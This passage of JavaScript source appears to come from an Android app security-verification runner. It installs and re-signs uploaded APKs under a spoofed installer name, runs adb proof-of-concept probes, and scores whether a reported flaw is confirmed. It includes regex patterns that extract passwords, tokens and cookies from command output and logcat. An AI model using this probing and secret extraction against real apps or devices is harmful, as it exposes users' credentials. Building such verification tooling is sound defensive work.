          if (/unknown option|unrecognized option/i.test(`${result.stdout}\n${result.stderr}`)) {
            result = await adbInstall(["install", "-r", "-g", "-t", "-i", SPOOF_INSTALLER, candidate], { timeoutMs: 180000, maxOutput: 20000 });
          }
          if (result.code === 0 && /Success/i.test(result.stdout)) {
            const after = await listThirdPartyPackages();
            const added = [...after].filter((item) => !before.has(item));
            const installedName = added[0] || packageHint || null;
            await grantInstallAppOps(installedName);
            return finalizeInstalled({ packageName: installedName, method: "install", installedByRunner: true, output: result.stdout.trim() });
          }
          await sleep(5000);
        }
      }
      // API 30+ rejects APKs that only carry a v1 signature. Re-sign a copy
      // with the local debug key so the package can be exercised in the
      // isolated emulator.
      if (/INSTALL_PARSE_FAILED_NO_CERTIFICATES|No signature found in package of version 2 or newer/i.test(`${result.stdout}\n${result.stderr}`)) {
        log(`re-signing ${path.basename(candidate)} for emulator install`);
        state.playCertB64 = state.playCertB64 || await apkSigningCertificateBase64(candidate).catch(() => null);
        const signed = await resignApk(candidate, tempRoot);
        if (signed) {
          installActions.push("Re-signed the APK with the runner's lab key so it could be installed on the emulator.");
          result = await installCandidate(signed);
          if (result.code === 0 && /Success/i.test(result.stdout)) {
            const after = await listThirdPartyPackages();
            const added = [...after].filter((item) => !before.has(item));
            const installedName = added[0] || packageHint || null;
            await grantInstallAppOps(installedName);
            return finalizeInstalled({ packageName: installedName, method: "install-resigned", installedByRunner: true, output: result.stdout.trim() });
          }
          if (/INSTALL_FAILED_UPDATE_INCOMPATIBLE/i.test(`${result.stdout}\n${result.stderr}`)) {
            const pkg = packageHint || await apkPackageName(candidate);
            if (await uninstallConflictingPackage(pkg)) {
              installActions.push("Uninstalled the previously installed package because its signature differed from the re-signed test build.");
              result = await installCandidate(signed);
              if (result.code === 0 && /Success/i.test(result.stdout)) {
                await grantInstallAppOps(pkg);
                return finalizeInstalled({ packageName: pkg || packageHint || null, method: "install-resigned-replaced", installedByRunner: true, output: result.stdout.trim() });
              }
            } else {
              return { error: `Existing ${pkg || "package"} has a different signature and could not be uninstalled. Use a clean device or install the matching signed build.` };
            }
          }
        }
      }
      if (/INSTALL_FAILED_MISSING_SPLIT/i.test(`${result.stdout}\n${result.stderr}`)) {
        return {
          skipped: true,
          reason: "The uploaded APK is a split base without its config splits. Upload the APKS/XAPK or all split APKs together.",
        };
      }
      if (extension === ".apk" || extension === "") {
        return { error: `Install failed: ${result.stderr || result.stdout}` };
      }
    }

    const discovered = await extractApks(file, tempRoot);
    if (!discovered.length) return { error: `Install failed: no APK splits found in ${path.basename(file)}.` };
    if (!state.playCertB64) {
      const originalBase = pickBaseApk(discovered);
      if (originalBase) state.playCertB64 = await apkSigningCertificateBase64(originalBase).catch(() => null);
    }
    let abis = await deviceAbis();
    let selection = filterCompatibleSplits(discovered, abis);
    let apks = selection.apks;
    if (selection.incompatible) {
      if (state.mode !== "emulator") {
        return {
          skipped: true,
          reason: `Package only contains ${selection.available.join(", ")} native libraries, but the emulator supports ${abis.join(", ")}. Use an external ARM64 device or upload a build with x86_64 libraries.`,
        };
      }
      const candidates = discovered.filter((file) => !splitTagForFile(file));
      const stripped = await stripNativeLibrariesFromApks(candidates.length ? candidates : discovered, tempRoot);
      if (!stripped) {
        return { skipped: true, reason: "The package's native libraries are incompatible with this emulator and could not be removed from the test copy." };
      }
      apks = stripped;
      stripNative = true;
      noteNativeStrip();
    } else if (stripNative) {
      const stripped = await stripNativeLibrariesFromApks(apks, tempRoot);
      if (!stripped) {
        return { skipped: true, reason: "The package's native libraries are incompatible with this emulator and could not be removed from the test copy." };
      }
      apks = stripped;
      noteNativeStrip();
    }
    if (state.armOnlyApp && !stripNative) {
      const device = await deviceAbiState();
      if (device.known && device.x86Guest) {
        const auto = await prepareAutoExtract(apks, tempRoot).catch(() => null);
        if (auto) {
          apks = auto.apks;
          installActions.push("Patched AndroidManifest.xml: extractNativeLibs=false → true.");
          if (auto.resigned) installActions.push(`Re-signed ${auto.resigned} split APK(s) with the runner's lab key.`);
          if (auto.packageName) await uninstallConflictingPackage(auto.packageName);
        }
      }
    }
    const translatorPatch = await patchArm64TranslatorApks(apks, tempRoot).catch((error) => { log("ARM64 translator patch error", String(error?.message || error)); return null; });
    if (translatorPatch?.apks?.length) {
      const summary = translatorPatch.patched.map((item) => `${item.library} (${item.count})`).join(", ");
      apks = translatorPatch.apks;
      installActions.push(`Patched unsupported ARM64 translator instruction(s) in ${summary} and re-signed ${apks.length} split APK(s) with the runner's lab key.`);
      recordSuiteEvent("info", `ARM64 translator patch: ${summary}`);
      log("ARM64 translator patch applied", summary);
      await switchToModernEmulatorForTranslatedApp().catch(() => false);
    }
    const installSplits = async () => {
      let installed = await adbInstall(["install-multiple", "-r", "-t", "-i", SPOOF_INSTALLER, "--bypass-low-target-sdk-block", ...apks], { timeoutMs: 300000, maxOutput: 30000 });
      if (/unknown option|unrecognized option/i.test(`${installed.stdout}\n${installed.stderr}`)) {
        installed = await adbInstall(["install-multiple", "-r", "-t", "-i", SPOOF_INSTALLER, ...apks], { timeoutMs: 300000, maxOutput: 30000 });
      }
      return installed;
    };
    let result = await installSplits();
    if (/INSTALL_FAILED_UPDATE_INCOMPATIBLE/i.test(`${result.stdout}\n${result.stderr}`)) {
      const base = apks.find((item) => /(?:^|\/)base\.apk$/i.test(item)) || apks.find((item) => !/config\./i.test(path.basename(item))) || apks[0];
      const pkg = packageHint || await apkPackageName(base);
      if (!(await uninstallConflictingPackage(pkg))) {
        return { error: `Existing ${pkg || "package"} has a different signature and could not be uninstalled. Use a clean device or install the matching signed build.` };
      }
      installActions.push("Uninstalled the previously installed package because its signature differed from the test build.");
      result = await installSplits();
    }
    if (result.code !== 0 || !/Success/i.test(result.stdout)) {
      return { error: `Install failed: ${result.stderr || result.stdout}` };
    }
    const after = await listThirdPartyPackages();
    const added = [...after].filter((item) => !before.has(item));
    return finalizeInstalled({ packageName: added[0] || packageHint || null, method: "install-multiple", installedByRunner: true, output: result.stdout.trim() });
  } finally {
    fs.rmSync(tempRoot, { recursive: true, force: true });
  }
}

function evaluate(commands, expect) {
  if (!expect || typeof expect !== "object") {
    return { present: false, matched: false, denial: false };
  }
  // Warm-up/setup commands are not the probe under test. Counting their
  // output let a deep-link PoC confirm from the launcher monkey output even
  // when the actual am start never ran.
  const all = commands.filter((command) => command.exit_code != null && !/^warmup-/i.test(String(command.id || "")) && !command.setup);
  const combinedStdout = all.map((command) => command.stdout || "").join("\n");
  const combinedStderr = all.map((command) => command.stderr || "").join("\n");
  let matched = true;
  let present = false;
  if (Number.isInteger(expect.exit_code)) {
    present = true;
    if (!all.every((command) => command.exit_code === expect.exit_code)) matched = false;
  }
  if (expect.stdout_nonempty === true) {
    present = true;
    if (!combinedStdout.trim()) matched = false;
  }
  if (expect.file_exists === true) {
    present = true;
    if (!commands.some((command) => command.file_exists === true)) matched = false;
  }
  if (Number.isInteger(expect.file_min_bytes)) {
    present = true;
    if (!commands.some((command) => Number(command.file_bytes || 0) >= expect.file_min_bytes)) matched = false;
  }
  for (const marker of Array.isArray(expect.stdout_contains) ? expect.stdout_contains : []) {
    present = true;
    if (!combinedStdout.includes(marker)) matched = false;
  }
  for (const marker of Array.isArray(expect.stdout_not_contains) ? expect.stdout_not_contains : []) {
    present = true;
    if (combinedStdout.includes(marker)) matched = false;
  }
  for (const marker of Array.isArray(expect.stderr_not_contains) ? expect.stderr_not_contains : []) {
    present = true;
    if (combinedStderr.includes(marker)) matched = false;
  }
  const denial = /Permission Denial|SecurityException|not debuggable|Permission denied|requires permission/i.test(`${combinedStdout}\n${combinedStderr}`);
  return { present, matched, denial };
}

async function captureScreenshot(reviewId) {
  const safeId = /^[A-Za-z0-9_-]+$/.test(reviewId || "") ? reviewId : null;
  if (!safeId) return null;
  const dir = path.join(DATA_DIR, "reviews", safeId, "android-evidence");
  fs.mkdirSync(dir, { recursive: true });
  const name = `${Date.now()}-screenshot.png`;
  const file = path.join(dir, name);
  const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
  const result = await run([...base, "exec-out", "screencap", "-p"], { timeoutMs: 30000, encoding: "binary", maxOutput: 12 * 1024 * 1024 });
  const buffer = Buffer.isBuffer(result.stdout) ? result.stdout : Buffer.from(result.stdout, "binary");
  if (result.code !== 0 || buffer.length < 100) return null;
  fs.writeFileSync(file, buffer);
  chownEvidencePath(path.dirname(file));
  return path.relative(DATA_DIR, file).split(path.sep).join("/");
}

function beginRun() {
  state.activeRuns += 1;
  if (state.idleTimer) {
    clearTimeout(state.idleTimer);
    state.idleTimer = null;
  }
}

function endRun() {
  state.activeRuns = Math.max(0, state.activeRuns - 1);
  scheduleIdleStop();
}

function scheduleIdleStop() {
  if (state.activeRuns > 0 || !state.ready || state.external) return;
  if (state.idleTimer) clearTimeout(state.idleTimer);
  const idleMs = state.mode === "playstore" ? PLAYSTORE_IDLE_STOP_MS : IDLE_STOP_MS;
  state.idleTimer = setTimeout(() => {
    stopEmulator("idle timeout").catch(() => {});
  }, idleMs);
  state.idleTimer.unref?.();
}

// `adb emu avd snapshot save` writes a disk-only snapshot that quickboot
// cannot load. A clean emulator exit writes a full quickboot snapshot, so
// snapshot creation has to stop the process and let it save.
async function stopEmulatorForSnapshot() {
  if (!state.emulator) return;
  state.stopping = true;
  await adb(["emu", "kill"], { timeoutMs: 15000 }).catch(() => null);
  // The snapshot itself is saved explicitly before this point. This wait is
  // only for the emulator process to exit; keep it short so a wedged process
  // cannot hold the prewarm for ten minutes.
  const deadline = Date.now() + 120000;
  while (Date.now() < deadline) {
    const qemu = await run(["pgrep", "-f", "qemu-system-x86"], { timeoutMs: 8000 }).catch(() => null);
    if (!qemu?.stdout?.trim()) break;
    await sleep(3000);
  }
  const still = await run(["pgrep", "-f", "qemu-system-x86"], { timeoutMs: 8000 }).catch(() => null);
  if (still?.stdout?.trim()) {
    log("snapshot save did not finish in time; killing the emulator");
    await run(["pkill", "-f", "qemu-system-x86"], { timeoutMs: 10000 }).catch(() => null);
  }
  await stopStaleNetsimd();
  stopEmulatorAdbProxy();
  state.emulator = null;
  state.serial = null;
  state.ready = false;
  state.deviceReviewId = null;
  state.avd = null;
  state.playstore = false;
  state.fridaReady = false;
  state.fridaServer = null;
  state.booting = null;
  state.stopping = false;
  log("emulator stopped for snapshot save");
}

async function stopEmulator(reason) {
  if (state.idleTimer) {
    clearTimeout(state.idleTimer);
    state.idleTimer = null;
  }
  if (state.external) {
    // Never reboot, disconnect, or modify a user-supplied device. Just forget
    // the transport so the next run re-resolves it.
    state.ready = false;
    state.serial = null;
    state.external = false;
    state.fridaReady = false;
    state.detail = `External device detached (${reason}). It is not modified by the runner.`;
    log("external device detached", reason);
    return;
  }
  try { state.bootAbort?.abort(); } catch { /* ignore */ }
  state.bootAbort = null;
  state.booting = null;
  state.startRequestedAt = 0;
  if (!state.emulator) {
    state.ready = false;
    state.deviceReviewId = null;
    state.detail = state.mode === "external"
      ? "Idle. The external device is contacted on the next verification."
      : "Idle. The emulator starts on the next verification.";
    return;
  }
  state.stopping = true;
  try {
    await adb(["emu", "kill"], { timeoutMs: 15000 }).catch(() => {});
  } finally {
    try { state.emulator.kill("SIGKILL"); } catch { /* ignore */ }
    // The launcher may have already exited while qemu keeps running.
    await run(["pkill", "-f", "qemu-system-x86"], { timeoutMs: 10000 }).catch(() => null);
    await stopStaleNetsimd();
    stopEmulatorAdbProxy();
    state.emulator = null;
    state.serial = null;
    state.ready = false;
    state.deviceReviewId = null;
    state.avd = null;
    state.playstore = false;
    state.fridaReady = false;
    state.fridaServer = null;
    state.booting = null;
    state.stopping = false;
    state.detail = `Emulator stopped (${reason}). It starts again on the next verification.`;
    log("emulator stopped", reason);
  }
}

function redactCommandOutput(value) {
  return String(value || "")
    .replace(/\b(password|passwd|pwd|pass|token|secret|api[_-]?key|session|cookie|authorization)(\s*[=:]\s*)([^,\s]+)/gi, "$1$2<REDACTED>")
    .replace(/"(password|passwd|pwd|token|secret|api[_-]?key|session|cookie|authorization)"(\s*:\s*)"[^"]*"/gi, '"$1"$2"<REDACTED>"');
}

async function discoverContentUris(apkFile) {
  const temp = fs.mkdtempSync(path.join(os.tmpdir(), "android-uris-"));
  try {
    const unzip = await run(["unzip", "-q", "-o", apkFile, "-d", temp], { timeoutMs: 60000, maxOutput: 10000 });
    if (unzip.code !== 0) return [];
    const uris = new Set();
    const walk = (dir) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) {
          walk(full);
          continue;
        }
        if (!entry.name.toLowerCase().endsWith(".dex")) continue;
        const text = fs.readFileSync(full).toString("latin1");
        for (const match of text.matchAll(/content:\/\/[A-Za-z0-9._~:/?#\[\]@!$&'()*+,;=%-]{3,300}/g)) {
          uris.add(match[0]);
        }
      }
    };
    walk(temp);
    return [...uris];
  } catch {
    return [];
  } finally {
    fs.rmSync(temp, { recursive: true, force: true });
  }
}

async function substituteProviderUri(argv, apkFile, cache) {
  for (let index = 0; index < argv.length; index += 1) {
    const match = String(argv[index] || "").match(/content:\/\/[^\s"'&]+/);
    if (!match) continue;
    const original = match[0];
    if (!original.endsWith("/")) continue;
    if (!cache.uris) cache.uris = await discoverContentUris(apkFile);
    const authority = original.slice("content://".length).replace(/\/.*$/, "");
    const candidates = cache.uris
      .filter((uri) => uri.startsWith(`content://${authority}/`) && uri.length > original.length)
      .sort((a, b) => a.length - b.length);
    if (!candidates.length) continue;
    argv[index] = String(argv[index]).replace(original, candidates[0]);
    return candidates[0];
  }
  return null;
}

function shellSafeArgv(argv) {
  const parts = (Array.isArray(argv) ? argv : []).map((item) => String(item ?? ""));
  if (parts[0] !== "shell" || parts.length <= 2) return parts;
  const command = parts.slice(1).map((token) => (
    /^[A-Za-z0-9_@%+=:,./-]+$/.test(token) ? token : shellQuote(token)
  )).join(" ");
  return ["shell", command];
}

async function runDynamicUiInput(value, packageName) {
  const started = Date.now();
  const text = String(value ?? "");
  await sleep(1200);
  const xml = await dumpUi().catch(() => null);
  const nodes = uiNodes(xml || "");
  const field = appEditFields(nodes, packageName || "", 1)[0];
  if (!field) {
    return { code: 1, stdout: "", stderr: "No editable input field was found for the UI payload.", duration_ms: Date.now() - started, timedOut: false };
  }
  const x = Math.round((field.bounds.x1 + field.bounds.x2) / 2);
  const y = Math.round((field.bounds.y1 + field.bounds.y2) / 2);
  await adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 }).catch(() => null);
  await sleep(250);
  // Replace any prefilled field value so the payload is not appended to it.
  await adb(["shell", "input", "keycombination", "113", "29"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["shell", "input", "keyevent", "67"], { timeoutMs: 15000 }).catch(() => null);
  await sleep(250);
  const keystrokes = keyEventCommandsForText(text);
  let stderr = "";
  if (keystrokes.unsupported) {
    return { code: 1, stdout: "", stderr: `Unsupported character in UI payload: ${keystrokes.unsupported}`, duration_ms: Date.now() - started, timedOut: false };
  }
  for (const command of keystrokes.commands) {
    const result = await adb(["shell", command], { timeoutMs: 20000 });
    if (result.code !== 0) {
      stderr = String(result.stderr || result.stdout || "Could not type the UI payload.").slice(0, 500);
      break;
    }
  }
  return {
    code: stderr ? 1 : 0,
    stdout: stderr ? "" : `Typed ${JSON.stringify(text)} into ${field.resourceId || field.text || "field"}\n`,
    stderr,
    duration_ms: Date.now() - started,
    timedOut: false,
  };
}

async function runDynamicTapAction() {
  const started = Date.now();
  const tapped = await tapActionButton();
  if (!tapped) {
    return { code: 1, stdout: "", stderr: "No actionable button was visible after the payload was delivered.", duration_ms: Date.now() - started, timedOut: false };
  }
  return {
    code: 0,
    stdout: `Tapped ${JSON.stringify(tapped.label)} at ${tapped.x},${tapped.y}\n${tapped.after || ""}`,
    stderr: "",
    duration_ms: Date.now() - started + (tapped.duration_ms || 0),
    timedOut: false,
  };
}

// Choose the right emulator image for the package's native ABIs before
// running the compatibility preflight. Switching after the preflight rejected
// 32-bit ARM packages against the API 34 x86_64 AVD even though the API 30
// x86 image supports them through ARM translation.
async function prepareEmulatorForPackage({ apkFile, filename, nativeAbis = [], deviceMode = DEFAULT_DEVICE_MODE } = {}) {
  const mode = normalizeDeviceMode(deviceMode);
  const profile = nativeAbiProfile(nativeAbis);
  let prefer32 = profile.prefer32;
  let stripNative = false;
  let minSdk = 0;
  if (mode === "emulator" && profile.mixed_x86_arm64) {
    // x86 + arm64 (+ arm32) with no x86_64: the API 34 x86_64 image has no
    // 32-bit x86 support, so it runs the APK as translated ARM64. That breaks
    // packers (360 Jiagu, etc.) that choose native assets from Build.CPU_ABI
    // and load an x86_64 helper into an AArch64 process. If minSdk allows the
    // API 30 x86 image, run the native x86 slice there instead.
    minSdk = await apkMinSdk(apkFile, filename).catch(() => 0);
    if (minSdk > API_LEVEL_32) {
      prefer32 = false;
      log("abi fallback:", `package ships 32-bit x86 libraries but requires API ${minSdk} (above the API ${API_LEVEL_32} x86 image); keeping API ${API_LEVEL} x86_64 with ARM64 translation`);
    } else {
      log("abi fallback:", `using API ${API_LEVEL_32} x86 emulator for native 32-bit x86 libraries (${profile.abis.join(", ")}; no x86_64 slice)`);
    }
  }
  if (mode === "emulator" && profile.arm32_only) {
    minSdk = minSdk || await apkMinSdk(apkFile, filename).catch(() => 0);
    const blocked = arm32FallbackBlockReason(nativeAbis, minSdk);
    if (blocked) {
      // No emulator image above API 30 contains 32-bit ARM translation. Use
      // the normal AVD and strip the incompatible native libraries from the
      // test copy so the runnable Java/Kotlin surface is still verified.
      prefer32 = false;
      stripNative = true;
      log("abi preflight:", blocked, "- stripping incompatible native libraries for the test copy");
    }
  }
  if (mode === "emulator" && prefer32 && !profile.mixed_x86_arm64) {
    log("abi fallback:", `using API ${API_LEVEL_32} x86 emulator${profile.arm32_only ? " with ARM translation" : ""} for ${profile.abis.join(", ") || "native libraries"}`);
  }
  state.abiPrefer32 = mode === "emulator" ? prefer32 : null;
  await ensureEmulator({ prefer32, mode });
  if (mode !== "emulator") return { ok: true, prefer32, stripNative: false };
  const compatibility = await emulatorCompatibility(apkFile, filename, nativeAbis).catch(() => ({ ok: true }));
  if (!compatibility.ok) {
    const currentApi = Number(state.apiLevel) || API_LEVEL;
    if (minSdk && minSdk > currentApi) {
      return { ok: false, reason: compatibility.reason, prefer32, stripNative: false };
    }
    log("abi preflight:", compatibility.reason, "- stripping incompatible native libraries for the test copy");
    stripNative = true;
  }
  return { ok: true, prefer32, stripNative };
}

async function handleRun(payload) {
  const packageManager = packageManagerCommand(payload.commands);
  if (packageManager) {
    return {
      status: 200,
      body: {
        status: "skipped",
        reason: `Package manager commands are controlled by the runner: adb ${packageManager.join(" ")}. Only the uploaded app under test is installed automatically.`,
      },
    };
  }
  const error = validateCommands(payload.commands, { allowStateChanging: payload.allow_state_changing === true });
  if (error) return { status: 400, body: { error } };
  const reviewId = String(payload.review_id || "");
  if (!/^[A-Za-z0-9_-]+$/.test(reviewId)) {
    return { status: 400, body: { error: "A valid review_id is required." } };
  }
  const runEncryptionKey = typeof payload.encryption_public_key === "string"
    && payload.encryption_public_key.includes("BEGIN PUBLIC KEY")
    ? payload.encryption_public_key
    : null;
  const apkRelative = String(payload.apk_path || "");
  const apkFile = path.resolve(DATA_DIR, apkRelative);
  if (!apkFile.startsWith(`${DATA_DIR}${path.sep}`)) {
    return { status: 400, body: { error: "apk_path must stay inside the review data directory." } };
  }
  if (!fs.existsSync(apkFile)) {
    return { status: 400, body: { error: "The uploaded package is not available." } };
  }
  const filename = String(payload.filename || path.basename(apkFile)).toLowerCase();
  if (filename.endsWith(".aab")) {
    return { status: 200, body: { status: "skipped", reason: "AAB dynamic verification is not enabled. Upload an APK or APKS." } };
  }

  if (Array.isArray(payload.gate_hints) && payload.gate_hints.length) state.gateHints = payload.gate_hints;
  const needsEmulator = payload.commands.some((command) => command.kind !== "tool");
  const needsTool = payload.commands.some((command) => command.kind === "tool");
  const deviceMode = normalizeDeviceMode(payload.device_mode);
  const useInstalledApp = payload.use_installed_app !== undefined
    ? Boolean(payload.use_installed_app)
    : deviceMode !== "emulator";
  let toolRoot = null;
  let toolApk = null;
  if (needsTool) {
    toolRoot = fs.mkdtempSync(path.join(os.tmpdir(), "android-tool-"));
    try {
      toolApk = await resolveToolApk(apkFile, filename, toolRoot);
    } catch (toolError) {
      fs.rmSync(toolRoot, { recursive: true, force: true });
      return {
        status: 200,
        body: {
          status: "failed",
          reason: `Could not prepare the APK for local tool analysis: ${String(toolError?.message || toolError)}`,
          device: state.serial,
          api_level: state.apiLevel,
        },
      };
    }
  }

  let prepared = { stripNative: false };
  if (needsEmulator) {
    const nativeAbis = await apkNativeAbis(apkFile, filename).catch(() => []);
    prepared = await prepareEmulatorForPackage({ apkFile, filename, nativeAbis, deviceMode });
    if (!prepared.ok) {
      if (toolRoot) fs.rmSync(toolRoot, { recursive: true, force: true });
      return {
        status: 200,
        body: { status: "skipped", reason: prepared.reason, device: state.serial, api_level: state.apiLevel },
      };
    }
    beginRun();
  }
  const started = Date.now();
  let installed = { packageName: null, method: "not_installed", installedByRunner: false };
  if (needsEmulator) {
    installed = await installPackage(apkFile, filename, payload.package_name || null, { useInstalled: useInstalledApp, installExternal: Boolean(payload.install_external), stripNative: Boolean(prepared.stripNative) });
    // The device may have been cleaned after a scan. A standalone PoC that
    // expects the installed app should reinstall the uploaded build instead of
    // skipping every storage/service probe.
    if (installed.skipped && state.mode === "external" && fs.existsSync(apkFile)
      && /not installed|not available in this mode/i.test(String(installed.reason || ""))) {
      log("preinstalled app missing; reinstalling the uploaded build for the PoC");
      installed = await installPackage(apkFile, filename, payload.package_name || null, { useInstalled: false, installExternal: true });
    }
    if (installed.error) {
      if (toolRoot) fs.rmSync(toolRoot, { recursive: true, force: true });
      endRun();
      return { status: 200, body: { status: "failed", reason: installed.error, device: state.serial, api_level: state.apiLevel } };
    }
    if (installed.skipped) {
      if (toolRoot) fs.rmSync(toolRoot, { recursive: true, force: true });
      endRun();
      return {
        status: 200,
        body: { status: "skipped", reason: installed.reason, device: state.serial, api_level: state.apiLevel },
      };
    }
  }

  if (needsEmulator) {
    const probeAbis = await apkNativeAbis(apkFile, filename).catch(() => []);
    const probe = await arm64BridgeSmoke(installed.packageName || payload.package_name || null, probeAbis).catch(() => null);
    if (probe) {
      endRun();
      return { status: 200, body: { status: "skipped", reason: probe.reason, device: state.serial, api_level: state.apiLevel } };
    }
  }

  const commands = [];
  const uriCache = {};
  let aborted = false;
  try {
    for (const command of payload.commands) {
      const kind = command.kind === "tool" ? "tool" : "adb";
      let argv = command.argv.map((item) => String(item));
      let substitutedUri = null;
      if (kind === "adb") {
        substitutedUri = await substituteProviderUri(argv, apkFile, uriCache);
      }
      let backupFile = null;
      let result;
      const largeOutput = /^(?:shell\s+)?(?:dumpsys\s+package|pm\s+dump)\b/i.test(argv.join(" "));
      if (kind === "adb" && command.ui_input) {
        result = await runDynamicUiInput(command.ui_input, installed.packageName || payload.package_name || "");
      } else if (kind === "adb" && command.tap_action) {
        result = await runDynamicTapAction();
      } else if (kind === "tool") {
        argv = argv.map((item) => item.replaceAll("<APK_PATH>", toolApk || apkFile));
        result = await run(argv, { timeoutMs: RUN_TIMEOUT_MS });
      } else if (argv[0] === "backup") {
        try {
          backupFile = backupPath(argv, reviewId);
        } catch (pathError) {
          commands.push({
            id: command.id || null,
            kind,
            argv,
            exit_code: null,
            stdout: "",
            stderr: String(pathError?.message || pathError),
            timed_out: false,
            duration_ms: 0,
          });
          aborted = true;
          break;
        }
        result = await runAdbBackup(argv, { timeoutMs: 180000 });
      } else {
        result = await adb(shellSafeArgv(argv), {
          timeoutMs: RUN_TIMEOUT_MS,
          ...(largeOutput ? { maxOutput: LARGE_COMMAND_OUTPUT } : {}),
        });
      }
      const isUiDump = argv.join(" ").includes("uiautomator") && /dump/i.test(argv.join(" "));
      const entry = {
        id: command.id || null,
        kind,
        argv,
        exit_code: result.code,
        stdout: truncate(isUiDump ? condenseUiDumpOutput(result.stdout) : result.stdout, largeOutput ? LARGE_COMMAND_OUTPUT : MAX_OUTPUT),
        stderr: truncate(result.stderr),
        timed_out: result.timedOut,
        duration_ms: result.duration_ms,
      };
      if (substitutedUri) entry.substituted_uri = substitutedUri;
      if (backupFile) {
        if (result.password_required) {
          entry.stderr = truncate([entry.stderr, "The device is asking for a backup password. The runner cannot confirm that prompt."].filter(Boolean).join("\n"));
        }
        attachBackupEvidence(entry, backupFile);
      }
      commands.push(entry);
      if (result.timedOut) {
        aborted = true;
        break;
      }
    }

    const launchedUi = commands.some((command) => command.kind !== "tool" && /\bam\s+(start|startservice|broadcast)/.test(command.argv.join(" ")));
    const screenshot = CAPTURE_SCREENSHOTS && needsEmulator && launchedUi ? await captureScreenshot(reviewId) : null;
    let logcatExcerpt = null;
    let logcatCandidates = [];
    let logcatScope = null;
    const sensitive = [];
    // Logcat is diagnostic evidence, not part of every adb probe. Collect it
    // only when the caller asks for it, when the plan explicitly reads logs, or
    // when a command failed and the log may explain why. Exported-component and
    // storage checks should not carry unrelated app logs in their evidence.
    const wantsLogcat = payload.collect_logcat === true
      || commands.some((command) => /logcat/i.test((command.argv || []).join(" ")))
      || commands.some((command) => command.timed_out || (command.exit_code != null && command.exit_code !== 0));
    if (needsEmulator && wantsLogcat) {
      const packageName = installed.packageName || payload.package_name || "";
      const logcat = await adb(["logcat", "-d", "-t", "800"], { timeoutMs: 30000, maxOutput: 60000 });
      const lines = String(logcat.stdout || "").split(/\r?\n/);
      const pids = packageName ? (await appProcesses(packageName)).map((item) => item.pid) : [];
      const scoped = appLogcat(lines, packageName, pids);
      const selected = scoped.lines.length ? scoped.lines : [];
      logcatScope = selected.length && scoped.parsed.length ? "app-process" : "no-app-lines";
      logcatExcerpt = truncate(selected.slice(-120).join("\n"), 8000);
      const candidates = findLogcatCandidates(scoped.parsed, packageName);
      for (const candidate of candidates) {
        if (candidate.rawValue) {
          sensitive.push({
            source: "android-logcat",
            kind: candidate.kind,
            label: `${candidate.tag} — ${candidate.reason}`,
            value: candidate.rawValue,
            metadata: { line: candidate.line, tag: candidate.tag, reason: candidate.reason },
          });
        }
      }
      logcatCandidates = candidates.map(({ rawValue, ...candidate }) => candidate);
    }

    for (const command of commands) {
      for (const item of command.backup_secrets || []) sensitive.push(item);
      const stdout = String(command.stdout || "");
      if (command.kind === "tool" || !/content\s+query|run-as/i.test(command.argv.join(" "))) continue;
      const pattern = /(password|passwd|pwd|secret|(?:access|refresh|id)[_-]?token|token|api[_-]?key|session|cookie|authorization)\b["']?\s*[=:]\s*([^,\s]+)/gi;
      let match;
      while ((match = pattern.exec(stdout))) {
        sensitive.push({
          source: "android-command",
          kind: "command-output-secret",
          label: `${match[1]} in ${command.argv.join(" ").slice(0, 80)}`,
          value: match[2],
          metadata: { command: command.argv.join(" ").slice(0, 200) },
        });
      }
    }

    const evaluation = evaluate(commands, payload.expect);
    const expectedMarkers = Array.isArray(payload.expect?.stdout_contains) ? payload.expect.stdout_contains : [];
    const emptyProvider = commands.some((command) => /\bcontent\s+query\b/i.test((command.argv || []).join(" "))
      && /No result found\./i.test(String(command.stdout || "")))
      && !expectedMarkers.some((marker) => /No result found\./i.test(String(marker)));
    let status = "inconclusive";
    let reason = "Commands completed without a configured expectation. Review the output manually.";
    if (commands.length && commands.every((command) => command.skipped)) {
      status = "inconclusive";
      reason = "No command in this plan could be executed on the device; the plan needs executable adb steps.";
    } else if (aborted) {
      status = "failed";
      reason = "A command exceeded the run timeout or could not be prepared.";
    } else if (evaluation.present && evaluation.matched && !emptyProvider) {
      status = "confirmed";
      reason = commands.some((command) => command.kind === "tool" && command.argv?.[0] === "curl")
        ? "The HTTP probe completed and matched the expected result."
        : commands.some((command) => command.kind === "tool")
          ? "The local signing tool output matched the expected result."
          : commands.some((command) => command.argv?.[0] === "backup")
            ? "adb backup completed and produced a backup file."
            : "The adb command matched the expected behavior.";
    } else if (evaluation.present && evaluation.matched && emptyProvider) {
      status = "inconclusive";
      reason = "The provider responded without a permission denial, but returned no rows. External exposure is not proven.";
    } else if (evaluation.present && evaluation.denial) {
      status = "not_reproduced";
      const denialText = commands
        .map((command) => `${command.stderr || ""}\n${command.stdout || ""}`)
        .join("\n");
      const runAsDenied = commands.some((command) => /\brun-as\b/i.test((command.argv || []).join(" ")))
        && /package not debuggable/i.test(denialText);
      reason = runAsDenied
        ? "run-as was denied because the package is not debuggable; this probe did not test a component permission."
        : "The component rejected the request with a permission or security error.";
    } else if (evaluation.present) {
      status = "inconclusive";
      const toolCommands = commands.filter((command) => command.kind === "tool");
      const toolRan = toolCommands.length > 0
        && toolCommands.every((command) => command.exit_code === 0 && String(command.stdout || "").trim());
      const backupMissing = payload.expect?.file_exists === true
        && !commands.some((command) => command.file_exists === true);
      if (toolRan) {
        status = "not_reproduced";
        reason = "The local signing tool ran successfully but the certificate did not match the expected profile.";
      } else if (backupMissing) {
        reason = "adb backup exited without producing application data. The archive was empty or contained only the header; Android 12+ also restricts adb backup.";
      } else if (emptyProvider) {
        reason = "The provider responded without a permission denial, but returned no rows. External exposure is not proven.";
      } else {
        reason = "The command output did not match the configured expectation. Review the command output manually.";
      }
    }
    const responseBody = {
      status,
      reason,
      device: state.serial,
      api_level: state.apiLevel,
      package_name: installed.packageName,
      install_method: installed.method,
      commands: commands.map((command) => ({
        ...command,
        stdout: redactCommandOutput(command.stdout),
        stderr: redactCommandOutput(command.stderr),
      })),
      screenshot_path: screenshot,
      logcat_excerpt: redactCommandOutput(logcatExcerpt),
      logcat_scope: logcatScope,
      logcat_candidates: logcatCandidates,
      sensitive,
      duration_ms: Date.now() - started,
    };
    sealRunPayload(responseBody, runEncryptionKey);
    return { status: 200, body: responseBody };
  } finally {
